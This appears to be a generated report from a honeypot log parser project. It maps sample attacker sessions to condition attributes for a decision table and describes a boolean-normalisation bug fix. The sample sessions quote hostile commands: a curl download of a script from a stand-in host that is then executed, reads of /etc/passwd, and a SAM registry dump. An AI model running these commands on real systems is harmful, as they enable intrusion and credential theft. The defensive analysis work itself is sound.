# Task 3.1 — Honeypot Log Parser

Generated: 2026-10-08T17:31:49.363604+00:00  
Source: `sample_session.jsonl` · sessions 2 · observations 12

## What this does

Parses JSONL honeypot sessions into `Observation` records, and converts every command  
into the **same 9 coarsened condition attributes** the Phase 2 decision table uses. That  
reuse is the point: the granular layer must see live traffic in exactly the representation  
it was analysed on, or the granules mean nothing.

Input format (one session per line):

```
{"session_id": "...", "src_ip": "...", "platform": "linux", "executor": "sh",
  "events": [{"ts": "...", "command": "...", "user": "...", "cwd": "..."}]}
```

Cowrie's native format is deliberately NOT parsed here — that is a thin adapter away, and  
keeping the core format explicit makes the parser testable without a honeypot.  
`session_from_technique()` builds synthetic sessions from the Atomic Red Team dataset so  
Phase 3 and the Phase 4 replay harness can run before any honeypot exists.

## Parsed sessions

### `s-001` (203.0.113.7) — 8 commands

Families seen: discovery, execution, file_ops, network_transfer, other · network=True · path=True · elevation=False

| #        | command                                                | family                  | network      | path         | elevation    |
| -------- | ------------------------------------------------------ | ----------------------- | ------------ | ------------ | ------------ |
| 0        | `whoami`                                               | discovery               | False        | False        | False        |
| 1        | `id`                                                   | discovery               | False        | False        | False        |
| 2        | `uname -a`                                             | discovery               | False        | False        | False        |
| <u>3</u> | <u>`cat /etc/passwd`</u>                               | <u>file_ops</u>         | <u>False</u> | <u>True</u>  | <u>False</u> |
| <u>4</u> | <u>`find / -name '*.conf' 2>/dev/null`</u>             | <u>discovery</u>        | <u>False</u> | <u>True</u>  | <u>False</u> |
| <u>5</u> | <u>`sudo -l`</u>                                       | <u>execution</u>        | <u>False</u> | <u>False</u> | <u>False</u> |
| <u>6</u> | <u>`curl -s http://198.51.100.9/p.sh -o /tmp/p.sh`</u> | <u>network_transfer</u> | <u>True</u>  | <u>True</u>  | <u>False</u> |
| <u>7</u> | <u>`chmod +x /tmp/p.sh && /tmp/p.sh`</u>               | <u>other</u>            | <u>False</u> | <u>True</u>  | <u>False</u> |

### `s-002` (203.0.113.8) — 4 commands

Families seen: discovery, persistence · network=False · path=True · elevation=True

| # | command                                           | family      | network | path | elevation |
| - | ------------------------------------------------- | ----------- | ------- | ---- | --------- |
| 0 | `whoami /priv`                                    | discovery   | False   | True | False     |
| 1 | `net user /domain`                                | discovery   | False   | True | False     |
| 2 | `reg save HKLM\SAM sam.hiv`                       | persistence | False   | True | True      |
| 3 | `schtasks /create /tn upd /tr calc.exe /sc daily` | persistence | False   | True | False     |

## Condition attributes produced

`binary_family`, `platform_group`, `executor`, `elevation_required`, `has_network`, `has_pipe_or_redirect`, `has_path`, `command_length_bucket`, `arg_count_bucket`

## Note on representation consistency (a bug this task caught)

The decision table is stored as CSV, so its attributes are **strings** (`"False"`), while  
live observations are built in memory from Python **bools** (`False`). Unnormalised, the  
indiscernibility key of a live observation never matched any granule, so every lookup  
silently returned zero candidates. `to_decision_row` now normalises booleans to the CSV  
string form, and `_is_true()` is used wherever attributes are aggregated — a non-empty  
string like `"False"` is truthy in Python, which made `any(...)` report `True` for  
everything.
